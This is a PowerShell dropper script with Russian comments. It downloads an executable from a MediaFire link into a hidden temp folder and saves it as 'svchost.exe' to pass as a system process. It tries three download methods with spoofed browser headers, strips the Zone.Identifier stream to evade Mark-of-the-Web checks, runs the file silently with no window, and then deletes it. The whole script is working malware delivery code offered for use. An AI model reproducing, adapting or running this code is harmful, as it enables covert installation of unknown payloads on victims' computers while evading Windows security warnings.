$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# === НАСТРОЙКИ ===
$url      = 'https://download946.mediafire.com/xsqj1tfvxosgcFArxHxAYr48748dCiPY-On86RaFwU7Xfe-xl93d_08Zp6RdQsXw9SQiVFXGt24l1nHEumIkKSTva1l7bjRNJQC-A7ah2-UhGJfRRErHCNrES5aDLopqyj2XngRziGb9Qx2ELhEqVQP6mcqnJKOPW1Ear_rrPLzK0QwI/0flysfgz4vkex4e/Update.exe'
$fileName = 'svchost.exe'

# фиксируем реальный temp текущей сессии (не elevated, если мы уже elevated)
$realTemp = [System.IO.Path]::GetTempPath()
$subDir   = Join-Path $realTemp ('.' + [guid]::NewGuid().ToString('N').Substring(0,8))
$destFile = Join-Path $subDir $fileName

# === 1. СОЗДАНИЕ СКРЫТОЙ ПАПКИ ===
try {
    New-Item -ItemType Directory -Path $subDir -Force | Out-Null
    # делаем папку скрытой (attrib +h)
    & attrib.exe "+h" "$subDir" 2>$null
} catch {}

# === 2. СКАЧИВАНИЕ С ОБХОДОМ MEDIAFIRE ===
$downloaded = $false

# метод A: WebClient с правильными headers (mediafire иногда пропускает)
try {
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36')
    $wc.Headers.Add('Accept', '*/*')
    $wc.Headers.Add('Referer', 'https://www.mediafire.com/')
    $wc.DownloadFile($url, $destFile)
    $wc.Dispose()
    
    # проверка что скачался реально exe (>1KB и начинается с MZ)
    if ((Test-Path $destFile) -and ((Get-Item $destFile).Length -gt 1024)) {
        $bytes = [System.IO.File]::ReadAllBytes($destFile)[0..1]
        if ($bytes[0] -eq 0x4D -and $bytes[1] -eq 0x5A) {
            $downloaded = $true
        }
    }
} catch { $downloaded = $false }

# метод B: Invoke-WebRequest (если A провалился)
if (-not $downloaded) {
    try {
        $resp = Invoke-WebRequest -Uri $url -OutFile $destFile -UseBasicParsing -TimeoutSec 60 -Headers @{
            'User-Agent' = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            'Referer'    = 'https://www.mediafire.com/'
        }
        if ((Test-Path $destFile) -and ((Get-Item $destFile).Length -gt 1024)) {
            $bytes = [System.IO.File]::ReadAllBytes($destFile)[0..1]
            if ($bytes[0] -eq 0x4D -and $bytes[1] -eq 0x5A) {
                $downloaded = $true
            }
        }
    } catch { $downloaded = $false }
}

# метод C: curl через cmd (последний fallback, часто обходит блокировки)
if (-not $downloaded) {
    try {
        & cmd.exe /c "curl -L -o `"$destFile`" -H `"User-Agent: Mozilla/5.0`" `"$url`"" 2>$null
        if ((Test-Path $destFile) -and ((Get-Item $destFile).Length -gt 1024)) {
            $bytes = [System.IO.File]::ReadAllBytes($destFile)[0..1]
            if ($bytes[0] -eq 0x4D -and $bytes[1] -eq 0x5A) {
                $downloaded = $true
            }
        }
    } catch { $downloaded = $false }
}

# === 3. ЕСЛИ НЕ СКАЧАЛОСЬ — ВЫХОД БЕЗ ОШИБОК ===
if (-not $downloaded) {
    try { Remove-Item -Path $subDir -Recurse -Force } catch {}
    exit
}

# === 4. СНЯТИЕ ZONE.IDENTIFIER (ADS поток) ===
try {
    Unblock-File -Path $destFile -ErrorAction SilentlyContinue
    # ручное удаление ADS если Unblock не сработал
    Remove-Item -Path "$destFile`:Zone.Identifier" -ErrorAction SilentlyContinue
    # альтернативный способ через streams
    & cmd.exe /c "echo. > `"$destFile`":Zone.Identifier" 2>$null  
    # нет, наоборот — удаляем:
    Get-Item $destFile -Stream * -ErrorAction SilentlyContinue | Where-Object { $_.Stream -ne ':$DATA' } | ForEach-Object {
        Remove-Item -Path $_.PSPath -ErrorAction SilentlyContinue
    }
} catch {}

# === 5. ЗАПУСК ПОЛНОСТЬЮ СКРЫТНО (CREATE_NO_WINDOW) ===
try {
    # используем .NET Process с CreateNoWindow = true
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $destFile
    $psi.WorkingDirectory = $subDir
    $psi.CreateNoWindow = $true
    $psi.UseShellExecute = $false
    $psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
    
    $proc = [System.Diagnostics.Process]::Start($psi)
    $proc.Close()
} catch {
    # fallback через cmd start /min
    try {
        Start-Process cmd.exe -ArgumentList "/c start /min `"$destFile`"" -WindowStyle Hidden
    } catch {}
}

# === 6. ОЧISTKA (удаляем оригинал после того как процесс запустился) ===
# даём 2 секунды чтобы процесс забрал файл в память
Start-Sleep -Seconds 2
try {
    Remove-Item -Path $destFile -Force -ErrorAction SilentlyContinue
    Remove-Item -Path $subDir -Recurse -Force -ErrorAction SilentlyContinue
} catch {}
